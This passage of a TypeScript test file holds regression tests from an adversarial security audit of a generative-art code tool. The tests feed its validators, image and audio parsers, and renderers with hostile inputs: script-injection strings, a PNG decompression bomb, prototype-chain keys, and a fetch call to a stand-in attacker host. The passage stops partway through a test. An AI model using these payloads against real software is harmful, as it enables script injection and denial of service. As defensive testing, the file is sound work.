import { describe, it, expect } from 'vitest';
import { readFileSync, existsSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import vm from 'node:vm';
import zlib from 'node:zlib';
import os from 'node:os';
import path from 'node:path';
import { mkdtempSync, rmSync } from 'node:fs';
import { NbeGenerator, validateNbeFieldLaw } from '../../../src/generators/nbe/NbeGenerator.js';
import { synthesizeParametricExemplar } from '../../../src/llm/ParametricExemplarSynthesizer.js';
import { expandShaderChunks } from '../../../src/generators/glsl/ShaderChunks.js';
import { decodePngSync } from '../../../src/render/RenderedIntricacy.js';
import { analyzeSoundHarmony } from '../../../src/aesthetic/critics/SoundHarmonyCritic.js';
import { analyzeTypography } from '../../../src/aesthetic/critics/TypographyCritic.js';
import { analyzeLayout } from '../../../src/aesthetic/critics/LayoutCritic.js';
import { DEFAULT_DESIGN_CONSTRAINTS } from '../../../src/aesthetic/types.js';
import { measureAudio } from '../../../src/music/MusicSoundArtifact.js';
import { recordAcceptedPiece, loadLearnedTasteGuidance, loadPieceExemplars } from '../../../src/learning/PieceExemplars.js';
import { inferScriptGlobalsFromCode, resolveLibraryIntent } from '../../../src/runtime-core/LibraryIntent.js';
import { createLiminalProductionEffects } from '../../../src/runtime-core/LiminalProductionEffects.js';
import { LLMClient } from '../../../src/llm/LLMClient.js';
import { getScaleNotes, generateExtendedProgression } from '../../../src/music/TheoryEngine.js';
import { getTemplate } from '../../../src/music/StructureTemplates.js';
import { SUPPORTED_LIMINAL_PRODUCTION_DOMAINS } from '../../../src/runtime-core/LiminalProductionEffects.js';
import { HeadlessRenderer } from '../../../src/render/HeadlessRenderer.js';
import { stripComments } from '../../../src/core/validators/stripComments.js';
import { scanImportSpecifiers } from '../../../src/core/validators/ImportSpecifiers.js';
import { scanJsCommentsAndStrings, scanJsCommentsAndStringsFallback, stripJsCommentsSafe } from '../../../src/core/validators/types.js';
import { HTMLValidator } from '../../../src/core/validators/HTMLValidator.js';
import { P5Validator } from '../../../src/core/validators/P5Validator.js';
import { ThreeValidator } from '../../../src/core/validators/ThreeValidator.js';
import { KineticWrapper } from '../../../src/generators/kinetic/KineticWrapper.js';
import { CanvasRecorder } from '../../../src/render/CanvasRecorder.js';
import { Domain } from '../../../src/types/domains.js';
import { CinemaValidator } from '../../../src/core/validators/CinemaValidator.js';
import { LibraryRulesValidator } from '../../../src/core/validators/LibraryRulesValidator.js';
import { blankJsCommentsAndStrings, stripTrailingHtmlComments, walkMarkup } from '../../../src/core/validators/types.js';
import { P5Wrapper } from '../../../src/core/wrappers/P5Wrapper.js';
import { GenericWrapper } from '../../../src/core/wrappers/GenericWrapper.js';
import { extractArtifactCode, gateArtifact } from '../../../src/core/ArtifactGate.js';
import { Exporter } from '../../../src/export/Exporter.js';
import { ToneGenerator } from '../../../src/generators/tone/ToneGenerator.js';
import { KineticGenerator } from '../../../src/generators/kinetic/KineticGenerator.js';
import { readdirSync } from 'node:fs';
import { isBalancedCode } from '../../../src/core/recovery/SourceRecovery.js';
import { HTMLWrapper } from '../../../src/utils/htmlWrapper.js';
import { isValidWavBuffer } from '../../../src/render/CanvasRecorder.js';
import { CodeValidator } from '../../../src/core/CodeValidator.js';
import { unservedScriptUrls } from '../../../src/utils/browserAssetFallbacks.js';

function loadKit(rel: string): Record<string, unknown> {
  const ctx = vm.createContext({ Math, Float32Array, Uint8Array, ArrayBuffer, DataView, btoa: (s: string) => Buffer.from(s, 'binary').toString('base64') });
  vm.runInContext(readFileSync(path.resolve(rel), 'utf8'), ctx);
  return ctx as Record<string, unknown>;
}

describe('Track 2 adversarial audit regressions (D1..D13 + C1..C3)', () => {
  it('D1 & D3: SinterCinema starfield3D runs with default warp=0 and renderWavBase64 honors named scales', () => {
    const kit = loadKit('vendor/sinter-kits/1.0.0/sinter-cinema.js');
    const sc = kit.SinterCinema as {
      draw: Record<string, (...a: unknown[]) => unknown>;
      renderWavBase64: (spec: unknown, dur: number, sr: number, seed: number) => string;
    };
    let arcs = 0;
    const mockCtx = {
      canvas: { width: 640, height: 360 },
      save() {}, restore() {}, translate() {}, rotate() {}, scale() {},
      beginPath() {}, closePath() {}, moveTo() {}, lineTo() {}, arc() { arcs++; }, rect() {}, clip() {},
      fill() {}, stroke() {}, fillRect() {}, strokeRect() {}, fillText() {}, setLineDash() {},
      measureText: (t: string) => ({ width: t.length * 8 }),
      createLinearGradient: () => ({ addColorStop() {} }),
    };
    sc.draw.starfield3D(mockCtx, 0.5, {});
    expect(arcs).toBe(180);

    const lydian = sc.renderWavBase64({ bpm: 120, rootMidi: 48, scale: 'lydian', voices: [{ type: 'pluck', euclid: [8, 5, 0], gain: 0.2 }] }, 2, 8000, 42);
    const minor = sc.renderWavBase64({ bpm: 120, rootMidi: 48, scale: [0, 2, 3, 5, 7, 10], voices: [{ type: 'pluck', euclid: [8, 5, 0], gain: 0.2 }] }, 2, 8000, 42);
    expect(lydian).not.toBe(minor);

    // D3: cinema exemplar API signatures & Tone.js vendored version exist
    const cinemaEx = synthesizeParametricExemplar('cinema', 'glass observatory');
    expect(cinemaEx).toMatch(/s\.cam\.begin\(ctx,\s*\{[^}]*\bx:\s*/);
    expect(cinemaEx).not.toContain('driftX');
    expect(cinemaEx).toContain('layeredPlate(s.layers.mid, (c) =>');
    expect(cinemaEx).toContain('cutoutPolygon(s.layers.fg,');
    expect(cinemaEx).not.toContain('wireframeSolid(');

    const toneEx = synthesizeParametricExemplar('tone', 'ambient glass');
    expect(toneEx).toContain('/vendor/tone/14.8.49/Tone.js');
    expect(existsSync('vendor/tone/14.8.49/Tone.js')).toBe(true);
    expect(unservedScriptUrls(toneEx)).toEqual([]);
  });

  it('D2: validateNbeFieldLaw blocks JS comments, </script>, Math.mod, Math.TAU, and escapes embedded JSON', () => {
    expect(validateNbeFieldLaw('[0, 0] /* </script><script>alert(1)</script> */').valid).toBe(false);
    expect(validateNbeFieldLaw('[0, 0] // </script>\n').valid).toBe(false);
    expect(validateNbeFieldLaw('[Math.mod(nx, 1), 0]').valid).toBe(false);
    expect(validateNbeFieldLaw('[Math.TAU, 0]').valid).toBe(false);
    expect(validateNbeFieldLaw('[Math.PI(), 0]').valid).toBe(false);
    expect(validateNbeFieldLaw('[Math.E(), 0]').valid).toBe(false);
    expect(validateNbeFieldLaw('[Math.SQRT2(), 0]').valid).toBe(false);
    expect(validateNbeFieldLaw('[Math.sin(nx * Math.PI), Math.cos(ny)]').valid).toBe(true);

    const html = new NbeGenerator().generate('test', {
      weights: { weights: [{ freq: 1, amp: 0.5, phaseX: 0, phaseY: 0, speed: 0.1 }], palette: { id: '</script><script>alert(1)</script>', stops: [[0, [0, 0, 0]], [1, [255, 255, 255]]] } },
    }).code;
    expect(html.includes('</script><script>alert(1)</script>')).toBe(false);
    expect(html).toContain('\\u003c/script>');
  });

  it('D4, D13 & C3: prototype-chain keys are rejected across ShaderChunks, sinter-music, sinter-look, TheoryEngine, StructureTemplates, NbeGenerator', () => {
    expect(expandShaderChunks('#include <sinter/constructor>')).toBe('// unknown sinter chunk: constructor\n');

    const musicKit = loadKit('vendor/sinter-kits/1.0.0/sinter-music.js').SinterMusic as {
      structure: (f: string) => unknown[];
      scaleNotes: (r: number, s: string) => number[];
      progression: (r: number, d: number[], s: string) => number[][];
      markov: (t: string[], n: number) => string[];
    };
    expect(musicKit.structure('constructor').length).toBe(4);
    expect(musicKit.scaleNotes(60, 'constructor').length).toBe(14);
    expect(musicKit.progression(60, [0, 1], 'toString').length).toBe(2);
    expect(musicKit.markov(['constructor', 'c4'], 4).length).toBe(4);

    expect(() => getScaleNotes('C', 'constructor', 4, 4)).toThrow(/Unknown scale type/);
    expect(() => generateExtendedProgression('C', 'toString')).toThrow(/Unknown extended progression/);
    expect(() => getTemplate('constructor')).toThrow(/Unknown structure template/);
    expect(new NbeGenerator().generate('test', { weights: 'constructor' as never }).code).toContain('"id":"aurora"');
  });

  it('D5: decodePngSync rejects decompression bombs and invalid PNG filter bytes', () => {
    const mk = (t: string, d: Buffer) => {
      const l = Buffer.alloc(4); l.writeUInt32BE(d.length, 0);
      return Buffer.concat([l, Buffer.from(t, 'ascii'), d, Buffer.alloc(4)]);
    };
    const sig = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(4096, 0); ihdr.writeUInt32BE(4096, 4); ihdr[8] = 8; ihdr[9] = 6;
    const bomb = Buffer.concat([sig, mk('IHDR', ihdr), mk('IDAT', zlib.deflateSync(Buffer.alloc(4096 * (4096 * 4 + 1)), { level: 9 })), mk('IEND', Buffer.alloc(0))]);
    expect(decodePngSync(bomb)).toBeNull();

    const ihdr2 = Buffer.alloc(13); ihdr2.writeUInt32BE(2, 0); ihdr2.writeUInt32BE(2, 4); ihdr2[8] = 8; ihdr2[9] = 6;
    const badFilter = Buffer.concat([sig, mk('IHDR', ihdr2), mk('IDAT', zlib.deflateSync(Buffer.from([99, 1, 2, 3, 4, 5, 6, 7, 8, 99, 9, 10, 11, 12, 13, 14, 15, 16]))), mk('IEND', Buffer.alloc(0))]);
    expect(decodePngSync(badFilter)).toBeNull();
  });

  it('D6 & D8: SoundHarmonyCritic fails closed on NaN audio and measureAudio handles empty/NaN/Infinity safely', () => {
    const report = analyzeSoundHarmony('', DEFAULT_DESIGN_CONSTRAINTS, { audio: { samples: new Float32Array(1024).fill(NaN), sampleRate: 8000 } });
    expect(report.score).toBe(0.05);
    expect(report.violations.some(v => v.rule === 'audio-non-finite')).toBe(true);

    const empty = measureAudio(new Float32Array(0));
    expect(empty.rms).toBe(0);
    expect(empty.spectralCentroidHz).toBe(0);

    const bad = measureAudio(new Float32Array([NaN, Infinity, -Infinity, 0.5]));
    expect(Number.isFinite(bad.rms)).toBe(true);
    expect(Number.isFinite(bad.peak)).toBe(true);
    expect(Number.isFinite(bad.spectralCentroidHz)).toBe(true);
  });

  it('D7: PieceExemplars blocks null-promptId pieces when holdout prompts are active', async () => {
    const d = mkdtempSync(path.join(os.tmpdir(), 't2-d7-'));
    try {
      const learnDir = path.join(d, '.sinter', 'learning');
      const { mkdirSync, writeFileSync } = await import('node:fs');
      mkdirSync(learnDir, { recursive: true });
      await recordAcceptedPiece(d, { name: 'shader-x', domain: 'shader', score: 0.95, prompt: 'p', source: 'float q=fbm(p+fbm(p));', at: '2026-12-01T00:00:00Z' });
      writeFileSync(path.join(learnDir, 'holdout-prompts.txt'), 'h1\n');
      expect(await loadLearnedTasteGuidance('shader', d)).toBe('');
      expect(await loadPieceExemplars('shader', d)).toEqual([]);
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });

  it('D9: LiminalProductionEffects raises unconfigured real LLMClient instances to 8192 for intricate domains', async () => {
    const c = new LLMClient({ model: 'qwen2.5-coder:7b', provider: 'ollama', baseUrl: 'http://127.0.0.1:1' });
    let capturedOpts: { maxTokens?: number } | undefined;
    c.generate = async (_s, _u, _sig, _r, _t, o) => { capturedOpts = o; return { success: true, code: '' }; };
    const fx = createLiminalProductionEffects({
      generator: c, evaluator: c,
      renderer: { preflightSandbox: () => ({}), render: async () => ({ success: true, errors: [] }), close: async () => {} } as never,
      generatorIdentity: 'g', evaluatorIdentity: 'e', rendererIdentity: 'r', stableLibraryPrompt: true,
    });
    await fx.generate({ identity: 'g', domain: 'cinema', prompt: 'test', startTransport: async () => {} } as never).catch(() => undefined);
    expect(capturedOpts?.maxTokens).toBe(8192);
  });

  it('D10: mineral-strata lavfi expression succeeds under ffmpeg', () => {
    const expr = "color=c=0x101820:s=480x270:r=24,geq=lum='128+90*sin(X/28+T*2.2)*cos(Y/24-T*1.4)':cb='128+60*sin(Y/36+T)':cr='128+60*cos(X/32-T)'";
    const out = execFileSync('ffmpeg', ['-v', 'error', '-nostdin', '-f', 'lavfi', '-i', expr, '-t', '0.1', '-f', 'null', '-'], { encoding: 'utf8' });
    expect(out).toBe('');
  });

  it('D11 & W2-D1: LibraryIntent and stripComments tokenize template interpolations and regex literals accurately', () => {
    expect(inferScriptGlobalsFromCode('const msg = "SinterLook.apply() SinterFlow.curl() SinterMusic.euclid()";')).toEqual([]);
    expect(inferScriptGlobalsFromCode('const a = `val=${SinterFlow.curl(1, 2)}`;')).toEqual(['sinter-flow']);
    expect(inferScriptGlobalsFromCode("const a = `${'`'}`; SinterFlow.curl(1, 2);")).toEqual(['sinter-flow']);
    expect(inferScriptGlobalsFromCode('const re = /SinterFlow.curl/;')).toEqual([]);
    expect(inferScriptGlobalsFromCode("const re = /'/; SinterFlow.curl(1, 2);")).toEqual(['sinter-flow']);
    expect(inferScriptGlobalsFromCode('const re = /\\/*/; SinterFlow.curl(1, 2);')).toEqual(['sinter-flow']);
    expect(stripComments("const re = /'/; /* drop */ SinterFlow.curl(1, 2);")).toContain('SinterFlow.curl(1, 2);');
    expect(stripComments('const re = /\\/*/; // drop\nSinterFlow.curl(1, 2);')).toContain('SinterFlow.curl(1, 2);');
    expect(stripComments("const a = `${'`'}`; /* drop */ SinterFlow.curl(1, 2);")).toContain('SinterFlow.curl(1, 2);');
    expect(() => resolveLibraryIntent('libraries: culori, roughjs, twgl', 'SinterFlow.curl(1,2,3)')).toThrow(/Library budget exceeded/);
  });

  it('D12 & W2-D6: TypographyCritic and LayoutCritic handle extreme aspect ratios and horizontal stripes', () => {
    const w = 10000, h = 4, rgba = new Uint8Array(w * h * 4);
    for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) {
      const v = x % 2 ? 0 : 255, i = (y * w + x) * 4;
      rgba[i] = rgba[i + 1] = rgba[i + 2] = v; rgba[i + 3] = 255;
    }
    const typo = analyzeTypography('<text font-size="20">HI</text>', DEFAULT_DESIGN_CONSTRAINTS, { frames: [{ width: w, height: h, rgba }] });
    const layout = analyzeLayout('', DEFAULT_DESIGN_CONSTRAINTS, { frames: [{ width: w, height: h, rgba }] });
    expect(typo.violations.some(v => v.rule === 'low-text-contrast')).toBe(false);
    expect(layout.violations.some(v => v.rule === 'empty-frame')).toBe(false);

    for (const [bw, bh] of [[10000, 4], [4, 10000], [5, 1000]]) {
      const buf = new Uint8Array(bw * bh * 4);
      for (let y = 0; y < bh; y++) for (let x = 0; x < bw; x++) {
        const v = (Math.abs(x - bw / 2) < bw * 0.15 && Math.abs(y - bh / 2) < Math.max(1, bh * 0.25)) ? 240 : 60;
        const i = (y * bw + x) * 4; buf[i] = buf[i + 1] = buf[i + 2] = v; buf[i + 3] = 255;
      }
      expect(analyzeLayout('', DEFAULT_DESIGN_CONSTRAINTS, { frames: [{ width: bw, height: bh, rgba: buf }] }).violations.some(v => v.rule === 'edge-clipping')).toBe(false);
    }

    const hs = new Uint8Array(4 * 10000 * 4);
    for (let y = 0; y < 10000; y++) for (let x = 0; x < 4; x++) {
      const v = y % 2 ? 0 : 255, i = (y * 4 + x) * 4; hs[i] = hs[i + 1] = hs[i + 2] = v; hs[i + 3] = 255;
    }
    expect(analyzeTypography('<text font-size="20">HI</text>', DEFAULT_DESIGN_CONSTRAINTS, { frames: [{ width: 4, height: 10000, rgba: hs }] }).violations.some(v => v.rule === 'low-text-contrast')).toBe(false);
  });

  it('W2-D7: HeadlessRenderer guards cinemaStepped when domain is cinema and page.evaluate is absent', async () => {
    const renderer = new HeadlessRenderer();
    const fakePage = {
      on() {}, setViewportSize: async () => {}, goto: async () => {}, setContent: async () => {},
      waitForFunction: async () => true, waitForTimeout: async () => {},
      screenshot: async () => Buffer.alloc(64), close: async () => {}, route: async () => {},
    };
    (renderer as unknown as { browser: unknown; context: unknown }).browser = { newContext: async () => ({ newPage: async () => fakePage, close: async () => {}, route: async () => {} }), close: async () => {} };
    (renderer as unknown as { context: unknown }).context = null;
    const res = await renderer.render('const s = SinterCinema.create({});', { domain: 'cinema', networkPolicy: 'allow', closePageAfterRender: true });
    expect(res.error ?? '').not.toContain('page.evaluate is not a function');
  });

  it('C1 & W2-D5: all SUPPORTED_LIMINAL_PRODUCTION_DOMAINS plus custom synthesize valid exemplars without // Code here', () => {
    const domains = [...SUPPORTED_LIMINAL_PRODUCTION_DOMAINS, 'custom'];
    const noVendorCheck = new Set(['svg', 'ascii', 'textgen', 'blender', 'nbe', 'datamosh']);
    for (const d of domains) {
      const code = synthesizeParametricExemplar(d, 'cobalt glass prism observatory');
      expect({ domain: d, fallback: code === '// Code here' }).toEqual({ domain: d, fallback: false });
      const v = CodeValidator.validate(code, d);
      expect({ domain: d, valid: v.valid, errors: v.errors }).toEqual({ domain: d, valid: true, errors: [] });
      if (!noVendorCheck.has(d)) {
        expect({ domain: d, unserved: unservedScriptUrls(code) }).toEqual({ domain: d, unserved: [] });
      }
    }
  });

  it('W3-D1/W3-D2/Comorbidity #1: canonical JS lexer handles stmt-head regex, postfix ++/--, Annex B <!--, and broken nested templates', () => {
    expect(stripComments('if (x) /"*/.test(y); /* drop */ const z = 1;')).not.toContain('drop');
    expect(stripComments('if (x) /"*/.test(y); /* drop */ const z = 1;')).toContain('const z = 1;');
    expect(stripComments('if (x) /a\\/*/.test(y); const z = 1;')).toContain('const z = 1;');
    expect(stripComments('const x = a++ / b; // drop me\nconst y = 1;')).not.toContain('drop me');
    expect(stripComments('const x = a-- / b; // drop me\nconst y = 1;')).not.toContain('drop me');
    expect(stripComments('const a = { k: 1 } / 2; // drop\nconst b = 1;')).not.toContain('drop');
    expect(stripComments('{ foo(); } /"*/.test(y); /* drop */ const z = 1;')).not.toContain('drop');
    expect(stripComments('<!-- single line comment\nconst alive = 1;')).not.toContain('single line');
    expect(stripComments('<!-- single line comment\nconst alive = 1;')).toContain('const alive = 1;');
    expect(inferScriptGlobalsFromCode('const x = a++ / b; // SinterFlow.curl(1,2)\n')).toEqual([]);
    expect(inferScriptGlobalsFromCode("if (x) /'/.test(y); SinterFlow.curl(1,2);")).toEqual(['sinter-flow']);
    expect(scanImportSpecifiers('const x = a++ / b; // import "bogus-pkg"\n')).toEqual([]);
    expect(stripJsCommentsSafe('const x = `${"`"}`; /* eval("x") */ const bad = ;')).not.toContain('eval("x")');
    expect(isBalancedCode('if (x) /"*/.test(y); const z = 1;')).toBe(true);
    expect(isBalancedCode('const x = `${ { a: 1 } }`;')).toBe(true);
    expect(isBalancedCode('const x = a++ / b; // unmatched (\nconst y = 1;')).toBe(true);
  });

  it('W3-D3 & Comorbidity #2: HTML surface classifier handles meta-descriptor/comment/semantic tags and CinemaValidator ignores comments/strings', () => {
    const metaHtml = `<!--SINTER-META-DESCRIPTOR {"domain":"freeform"} -->\n<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><p>Do not throw or use SinterFlow.curl()</p><canvas></canvas><script>console.log("ok");</script></body></html>`;
    expect(inferScriptGlobalsFromCode(metaHtml)).toEqual([]);
    expect(CodeValidator.validate(metaHtml, 'freeform').errors).toEqual([]);
    expect(inferScriptGlobalsFromCode('<!-- comment -->\n<div>SinterFlow.curl()</div><script>console.log(1);</script>')).toEqual([]);
    expect(inferScriptGlobalsFromCode('<header>SinterFlow.curl()</header><script>console.log(1);</script>')).toEqual([]);
    expect(CodeValidator.validate('const s = "<script></script>"; throw new Error("boom");', 'p5').errors.some((e) => e.includes('throw statement'))).toBe(true);

    const cinema = CinemaValidator.validate('const s = SinterCinema.create({}); // avoid Math.random()\n// fetch("https://evil.example")\nconst lbl = "Math.random() fetch(x)";\ns.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});');
    expect(cinema).toEqual({ valid: true, errors: [] });
  });

  it('W3-D4 & Comorbidity #3: HTMLWrapper.injectIntoHead avoids Quirks Mode and script strings, and HeadlessRenderer sets step mode for freeform SinterCinema', async () => {
    const upper = '<!DOCTYPE html><html><HEAD></HEAD><body><script>window.__tag="<head>";</script></body></html>';
    const injectedUpper = HTMLWrapper.injectIntoHead(upper, '<script>window.__sinterStepMode=true;</script>', 'start');
    expect(injectedUpper.startsWith('<!DOCTYPE html>')).toBe(true);
    expect(injectedUpper).toContain('<HEAD><script>window.__sinterStepMode=true;</script></HEAD>');
    expect(injectedUpper).toContain('window.__tag="<head>"');

    const attr = '<!DOCTYPE html><html><head lang="en"></head><body></body></html>';
    expect(HTMLWrapper.injectIntoHead(attr, '<script>1</script>', 'start')).toContain('<head lang="en"><script>1</script></head>');

    const commented = '<!-- <head> -->\n<!DOCTYPE html><html><body><script>const s = "<head>";</script></body></html>';
    const injectedNoHead = HTMLWrapper.injectIntoHead(commented, '<script>window.__x=1;</script>', 'start');
    expect(injectedNoHead.indexOf('<!DOCTYPE html>')).toBeLessThan(injectedNoHead.indexOf('<script>window.__x=1;</script>'));
    expect(injectedNoHead).toContain('const s = "<head>"');

    const noHeadDoc = '<!DOCTYPE html><body><script>window.__x=1;</script></body>';
    const ensured = (HTMLWrapper as unknown as { ensureCinemaKitScripts: (h: string) => string }).ensureCinemaKitScripts(noHeadDoc);
    expect(ensured.startsWith('<!DOCTYPE html>')).toBe(true);
    expect(ensured).toContain('sinter-cinema.js');

    let capturedHtml = '';
    const renderer = new HeadlessRenderer();
    const fakePage = {
      on() {}, setViewportSize: async () => {}, goto: async () => {},
      setContent: async (html: string) => { capturedHtml = html; },
      waitForFunction: async () => true, waitForTimeout: async () => {},
      evaluate: async () => false,
      screenshot: async () => Buffer.alloc(64), close: async () => {}, route: async () => {},
    };
    (renderer as unknown as { browser: unknown; context: unknown }).browser = { newContext: async () => ({ newPage: async () => fakePage, close: async () => {}, route: async () => {} }), close: async () => {} };
    (renderer as unknown as { context: unknown }).context = null;
    const freeformCinema = '<!DOCTYPE html><html><HEAD></HEAD><body><canvas></canvas><script>SinterCinema.create({width:160,height:90});</script></body></html>';
    await renderer.render(freeformCinema, { domain: 'freeform', networkPolicy: 'allow', closePageAfterRender: true });
    expect(capturedHtml).toContain('<HEAD><script>window.__sinterStepMode=true;</script>');
    expect(capturedHtml.startsWith('<!DOCTYPE html>')).toBe(true);
  });

  it('W3-D5: isValidWavBuffer strictly validates RIFF size, chunk bounds, duplicates, byteRate, alignment, trailing bytes, and 45-byte 8-bit WAVs', () => {
    const buildWav = (opts: { sampleRate?: number; channels?: number; bits?: number; dataBytes?: number; extra?: Buffer; riffOverride?: number; dataFirst?: boolean; fmtSize?: number; byteRateOverride?: number } = {}) => {
      const sr = opts.sampleRate ?? 8000;
      const ch = opts.channels ?? 1;
      const bits = opts.bits ?? 16;
      const blockAlign = ch * (bits / 8);
      const dataLen = opts.dataBytes ?? blockAlign;
      const fmtPayloadLen = opts.fmtSize ?? 16;
      const fmt = Buffer.alloc(8 + Math.min(fmtPayloadLen, 16));
      fmt.write('fmt ', 0, 'ascii');
      fmt.writeUInt32LE(fmtPayloadLen, 4);
      fmt.writeUInt16LE(1, 8);
      fmt.writeUInt16LE(ch, 10);
      fmt.writeUInt32LE(sr, 12);
      fmt.writeUInt32LE(opts.byteRateOverride ?? sr * blockAlign, 16);
      fmt.writeUInt16LE(blockAlign, 20);
      fmt.writeUInt16LE(bits, 22);
      const data = Buffer.alloc(8 + dataLen);
      data.write('data', 0, 'ascii');
      data.writeUInt32LE(dataLen, 4);
      const body = opts.dataFirst ? Buffer.concat([data, fmt, opts.extra ?? Buffer.alloc(0)]) : Buffer.concat([fmt, data, opts.extra ?? Buffer.alloc(0)]);
      const header = Buffer.alloc(12);
      header.write('RIFF', 0, 'ascii');
      header.writeUInt32LE(opts.riffOverride ?? (4 + body.length), 4);
      header.write('WAVE', 8, 'ascii');
      return Buffer.concat([header, body]);
    };
    const max = 1024 * 1024;
    expect(isValidWavBuffer(buildWav({ bits: 8, dataBytes: 1 }), max)).toBe(true);
    expect(isValidWavBuffer(buildWav({ bits: 16, dataBytes: 4 }), max)).toBe(true);
    expect(isValidWavBuffer(buildWav({ dataFirst: true, fmtSize: 1_000_000 }), max)).toBe(false);
    const junk = Buffer.alloc(12); junk.write('JUNK', 0, 'ascii'); junk.writeUInt32LE(50000, 4);
    expect(isValidWavBuffer(buildWav({ extra: junk }), max)).toBe(false);
    expect(isValidWavBuffer(buildWav({ extra: Buffer.from([1, 2, 3]) }), max)).toBe(false);
    expect(isValidWavBuffer(buildWav({ extra: Buffer.alloc(20, 0xaa) }), max)).toBe(false);
    expect(isValidWavBuffer(buildWav({ riffOverride: 0 }), max)).toBe(false);
    expect(isValidWavBuffer(buildWav({ riffOverride: 0xffffffff }), max)).toBe(false);
    expect(isValidWavBuffer(buildWav({ bits: 16, dataBytes: 3 }), max)).toBe(false);
    expect(isValidWavBuffer(buildWav({ byteRateOverride: 123 }), max)).toBe(false);
    const dupFmt = buildWav({ bits: 16, dataBytes: 4 });
    const extraFmt = dupFmt.subarray(12, 36);
    const dupBuf = Buffer.concat([dupFmt, extraFmt]);
    dupBuf.writeUInt32LE(dupBuf.length - 8, 4);
    expect(isValidWavBuffer(dupBuf, max)).toBe(false);
  });

  it('W3-D6: sinter-cinema warm-up loop applies act-level optics.persist on jump/seek', () => {
    const fills: string[] = [];
    const mkCanvas = () => ({
      width: 160,
      height: 90,
      style: {},
      setAttribute() {},
      getContext: (kind: string) => (kind === '2d' ? {
        canvas: { width: 160, height: 90 },
        fillStyle: '',
        globalCompositeOperation: '',
        globalAlpha: 1,
        save() {}, restore() {}, translate() {}, rotate() {}, scale() {}, setTransform() {}, clearRect() {},
        beginPath() {}, closePath() {}, moveTo() {}, lineTo() {}, arc() {}, rect() {}, clip() {},
        fill() {}, stroke() {}, strokeRect() {}, fillText() {}, setLineDash() {}, drawImage() {},
        fillRect() { fills.push(this.fillStyle); },
        measureText: (t: string) => ({ width: t.length * 8 }),
        createLinearGradient: () => ({ addColorStop() {} }),
      } : null),
    });
    const doc = {
      body: { appendChild() {}, firstChild: null },
      getElementById: () => null,
      createElement: () => mkCanvas(),
    };
    const win: Record<string, unknown> = {
      document: doc,
      performance: { now: () => 0 },
      requestAnimationFrame: () => 1,
      cancelAnimationFrame() {},
      __sinterStepMode: true,
    };
    const ctx = vm.createContext({ window: win, globalThis: win, document: doc, Math, Float32Array, Uint8Array, ArrayBuffer, DataView, Promise });
    vm.runInContext(readFileSync(path.resolve('vendor/sinter-kits/1.0.0/sinter-cinema.js'), 'utf8'), ctx);
    const sc = win.SinterCinema as { create: (opts: unknown) => { act: (...a: unknown[]) => void } };
    const stage = sc.create({ width: 160, height: 90, fps: 10, duration: 2, style: 'custom', optics: { persist: 0 } });
    stage.act('a', 0, 2, { optics: { persist: 0.85 } }, () => {});
    (win.__sinterStep as (t: number, f: number, fps: number) => void)(1.0, 10, 10);
    const persistFills = fills.filter((c) => c.startsWith('rgba(0,0,0,'));
    expect(persistFills.length).toBeGreaterThanOrEqual(6);
    expect(persistFills.every((c) => c !== 'rgba(0,0,0,1)')).toBe(true);
    expect(persistFills[0]).toMatch(/^rgba\(0,0,0,0\.15/);
  });

  it('W3-D7, W3-D8, W3-D9: LayoutCritic border threshold, NBE binary operator allowlist, and TypographyCritic 720p stride', () => {
    for (const [w, h] of [[160, 10000], [180, 10000], [200, 10000]]) {
      const rgba = new Uint8Array(w * h * 4);
      for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) {
        const v = Math.round(128 + 100 * Math.sin(x * 0.25) * Math.cos(y * 0.05));
        const i = (y * w + x) * 4;
        rgba[i] = rgba[i + 1] = rgba[i + 2] = v;
        rgba[i + 3] = 255;
      }
      expect(analyzeLayout('', DEFAULT_DESIGN_CONSTRAINTS, { frames: [{ width: w, height: h, rgba }] }).violations.some((v) => v.rule === 'edge-clipping')).toBe(false);
    }

    expect(validateNbeFieldLaw('[nx in t, 0]').valid).toBe(false);
    expect(validateNbeFieldLaw('[nx instanceof t, 0]').valid).toBe(false);
    expect(validateNbeFieldLaw('[nx > 0 ? nx + ny : ~0, t % 1]').valid).toBe(true);

    const w = 1280, h = 720, rgba = new Uint8Array(w * h * 4);
    for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) {
      const v = (y >= 5 && y <= 19 && x >= 100 && x <= 500) ? 245 : 20;
      const i = (y * w + x) * 4;
      rgba[i] = rgba[i + 1] = rgba[i + 2] = v;
      rgba[i + 3] = 255;
    }
    const typo = analyzeTypography('<text font-size="14">HEADLINE</text>', DEFAULT_DESIGN_CONSTRAINTS, { frames: [{ width: w, height: h, rgba }] });
    expect(typo.violations.some((v) => v.rule === 'low-text-contrast')).toBe(false);
  });

  it('Comorbidity #5: music synthesizes valid brief-derived exemplars while removed revideo/hyperframes and unknown/processing keep placeholder', () => {
    const a = synthesizeParametricExemplar('music', 'cobalt glass prism observatory');
    const b = synthesizeParametricExemplar('music', 'crimson volcanic forge');
    expect(a.includes('// Code here')).toBe(false);
    expect(a !== b).toBe(true);
    const va = CodeValidator.validate(a, 'music');
    expect({ valid: va.valid, errors: va.errors }).toEqual({ valid: true, errors: [] });
    expect(synthesizeParametricExemplar('revideo', 'cobalt glass')).toBe('// Code here');
    expect(synthesizeParametricExemplar('hyperframes', 'cobalt glass')).toBe('// Code here');
    expect(synthesizeParametricExemplar('unknown', 'test')).toBe('// Code here');
    expect(synthesizeParametricExemplar('processing', 'test')).toBe('// Code here');
  });

  it('W4-D1, W4-D2 & Comorbidity #4: Babel primary and fallback scanners agree on for-await, modifiers, methods, and Annex B comments', () => {
    const cases = [
      'for await (const x of y) /"*/.test(x); /* drop */ const z = 1;',
      'for await (const x of y) { a(); } /"*/.test(x); /* drop */ const z = 1;',
      'async function f() {} /"*/.test(x); /* drop */ const z = 1;',
      'async function* gen() {} /"*/.test(x); /* drop */ const z = 1;',
      'export function f() {} /"*/.test(x); /* drop */ const z = 1;',
      'export default function() {} /"*/.test(x); /* drop */ const z = 1;',
      'export class C {} /"*/.test(x); /* drop */ const z = 1;',
      'export default class {} /"*/.test(x); /* drop */ const z = 1;',
